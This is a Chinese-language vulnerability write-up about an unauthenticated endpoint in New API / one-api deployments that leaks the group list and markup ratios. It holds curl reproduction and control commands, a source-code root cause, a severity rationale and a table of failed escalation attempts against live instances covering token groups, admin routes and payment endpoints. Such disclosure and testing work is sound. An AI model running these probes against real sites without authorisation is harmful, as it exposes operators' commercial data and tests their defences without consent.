# new-api / one-api 系 GET /api/user/groups 匿名可读全局分组与加价倍率表

## 一、适用面

- 产品：New API (Calcium-Ion/new-api) / one-api 系，含各类 fork 与定制构建。
- 实测成立代际：`0.4.0`、`0.6.0-rc.9`、`0.7.0-rc.11`、`v0.9.5`（上游 HEAD `8faf1d4` 源码同样）。
- 入口：`GET /api/user/groups`
- 定性：info-expose / low。**是上游既定语义，不是 fork 独有的中间件漏挂，也不是全站鉴权失效。**

## 二、前置条件

1. 无需任何账号、Cookie、Authorization 头或 `sk-` 密钥；纯匿名只读，单发即可定性。
2. **必须直连源站**：`curl --noproxy '*'`，或 python `requests(trust_env=False)`。走本机 mitm/平台代理会改写响应，是这条最常见的假阴性来源。
3. 串行间隔 ≥3s，只读、不放大。
4. 目标前面若有 CDN/WAF，先确认返回体是 `application/json` 而不是 HTML 挑战页。

## 三、复现步骤

### 3.1 指纹（记录代际，两处版本标识都要记）

```bash
T=http://<SOURCE_IP>:<PORT>
curl -sS --noproxy '*' "$T/api/status" | jq '{version,system_name,server_address}'
curl -sSI --noproxy '*' "$T/api/status" | grep -i '^x-new-api-version'
```

> 注意：同一实例的 `/api/status` 里的 `version` 字段与响应头 `X-New-Api-Version` 可能不一致
> （实测某生产实例：status 报 `0.6.0-rc.9`，响应头报 `0.7.0-rc.11`，3033 与 443 一致）。
> 判定代际时以源码/响应头为准，两个值都记下来，不要只信一个。

### 3.2 主判据（零凭据一发）

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -o groups.body -D groups.hdr \
  -w '%{http_code} %{size_download}\n' "$T/api/user/groups"
```

命中形态：

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
X-New-Api-Version: <ver>
（无 Set-Cookie）

{"data":{"<组名>":{"desc":"<描述>","ratio":<倍率数字>}, ...},"success":true}
```

实测样本：1925B / 37 个分组 / `md5=b14dd284e02a7d25baa20955cda45eff` / 零 Set-Cookie。
（md5 是单个实例的指纹，换目标会不同，判据看的是「200 + 业务 JSON + 零会话」形态。）

HTTPS 入口对照（证明 nginx → 同一后端）：

```bash
curl -sS -k --noproxy '*' "https://<DOMAIN>/api/user/groups" | md5sum
# 与源站口 body 的 md5 逐字节相同
```

### 3.3 四态对照（四条缺一不可，否则容易误判）

```bash
# ① 鉴权基线：同前缀其它路由必须还在鉴权（排除"全站放行"）
curl -sS --noproxy '*' -o /dev/null -w 'self=%{http_code}/%{size_download}\n' "$T/api/user/self"
#   期望 401/91B  {"code":"AUTH_UNAUTHORIZED","message":"Unauthorized, invalid access token",...}

# ② 同实例定价路由对照（边界不一致的直接证据）
curl -sS --noproxy '*' -o /dev/null -w 'pricing=%{http_code}/%{size_download}\n' "$T/api/pricing"
#   期望 401

# ③ 未注册基线：随机路径应 404（排除"200 是 SPA 兜底"）
curl -sS --noproxy '*' -w 'rand=%{http_code}/%{size_download}\n' "$T/api/zz_rand_q8w3"
#   期望 404/116B  {"error":{"message":"Invalid URL (GET /api/zz_rand_q8w3)"}}

# ④ 方法级负对照（证明 200 是真实注册路由，而非单段通配伪装）
curl -sS --noproxy '*' -X POST -w 'post=%{http_code}/%{size_download}\n' "$T/api/user/groups"
#   期望 404/111B  {"error":{"message":"Invalid URL (POST /api/user/groups)"}}
```

四条同时成立 ⇒ 该路由**匿名可达且仅方法 GET 注册**。

### 3.4 提取泄露面

```bash
jq -r '.data | to_entries[] | "\(.value.ratio)\t\(.key)\t\(.value.desc)"' groups.body \
  | sort -rn | head -20
```

实测统计：37 个分组，`ratio` 值域 1–7。梯队样例：
`原价Gemini=7`、`Openai=3.5`、`A-Claude/AWS/ClaudeCode=3`、`Gemini=1.8`、`gpt51/gpt52=1.5`。
覆盖上游线路族：Claude / Gemini / Codex / Grok / Kimi / Veo / Sora / Midjourney / DeepSeek 等。

## 四、源码根因（上游 HEAD 8faf1d4 精确树）

```go
// router/api-router.go:91
userRoute.GET("/groups", controller.GetUserGroups)   // 无任何 middleware
                                                     // 注册在 selfRoute.Use(middleware.UserAuth()) 之外

// controller/group.go:26-51  GetUserGroups
userId := c.GetInt("id")        // 匿名请求无上下文 → 0
...
model.GetUserGroup(0)           // 查无此人 → 返回空组
service.GetUserUsableGroups("") // 传入空组

// service/group.go:14-42  GetUserUsableGroups(userGroup)
if userGroup == "" {
    // 跳过 GroupSpecialUsableGroup 分支
    return GetUserUsableGroupsCopy()   // 原样返回全局 userUsableGroups 表
}
```

结论：该路径在上游 new-api 中就是「匿名可读全局可用分组」的既定语义，
不是本实例/fork 遗漏挂了中间件，因此**不应主张鉴权绕过**。

## 五、影响与定级依据（诚实边界）

- 泄露字段逐个核查：37 项的键只有 `desc` 与 `ratio`。**不含**用户名、邮箱、额度、余额、密钥或任何凭据。
- 真实价值：完整暴露该 API 站的**上游模型供给结构**（各厂商线路）与**对外加价倍数**，
  属于可直接变现的竞争情报与选渠道依据（谁能打几折、原价线在哪、哪条线路被标到 3–7 倍）。
- 因无身份/资金影响、且属上游既定设计语义 ⇒ **low**。

## 六、升级路径：全部阴性，命中即停手

以下均在同类生产实例上实测证否，不要反复投入：

| 尝试 | 结果 |
|---|---|
| 参数 `?group=` / `?user_id=` / `?id=` / `?token=`，头 `New-Api-User:1`、`Bearer sk-fake` 六变体 | 响应 md5 恒等（无注入、无 IDOR/BOLA） |
| 泄露组名写入 `POST /api/token/` 的 `group` 字段 | 建令牌可成功（AddToken 不校验），但 relay 时被 distributor 拦：403「令牌分组 X 已被禁用」 |
| 自建账号（注册开放的实例）→ 打管理面 | AdminAuth 7/7「权限不足」；`PUT /api/user/self` 带正确原密码仍回读 `quota=0/role=1/group=default`（白名单剥离） |
| `unlimited_quota=true` 令牌 | `/v1/models` 200，但 chat 全 503 `model_not_found`（该实例 0 渠道） |
| 访问控制验证 token 的 group（Azure / 原价Gemini / auto / vip2） | relay 一律 403「令牌分组已被禁用」（distributor 有闸） |
| topup 兑换码 / stripe / `/api/user/pay` | 兑换码全无效；stripe 47B「拉起支付失败」；pay 65B「未配置支付信息」（建单在 `GetEpayClient()==nil` 判空之后，无单可兑） |
| withdraw 家族 | 66B 权限不足 |
| 账密横向 | 一个实例的账号/令牌在其它端口实例全部无效 |

⇒ 该路由属**只读配置泄露**，无参数面、不可升级为身份或调账。

## 七、证伪条件

任一条成立则本条不适用：

1. 无凭据 `GET /api/user/groups` 返回 **401/91B**（与 `/api/user/self` 同形）⇒ 该实例已修。
2. 返回 **404 `Invalid URL`**（与随机路径同形）⇒ 该路由未注册。
3. 返回 200 但不是 `{"data":{"<组>":{"desc","ratio"}}}` 业务 JSON（例如 HTML 挑战页）⇒ 不是本漏洞。

## 八、常见失败原因

1. **走了代理**（平台 mitm / 本机 http_proxy）→ 响应被改写或降级，长 401 或空体。必须 `--noproxy '*'`。
2. **打到同 IP 的另一个端口**：多端口常是独立实例、独立限速桶，缺陷不一定都成立，逐个试。
3. **误打 `/api/user/self/groups`**：那条挂在 `selfRoute` 下要鉴权，401 是正常的，别当成阴性。
4. **CDN/WAF 挑战页**：先 `-D-` 看 `Content-Type`，不是 JSON 就换直连源站 IP:端口。
5. **只做单发不看对照**：没有「self 401 + 随机路径 404 + POST 404」三条对照，200 可能来自通配/兜底，结论不可信。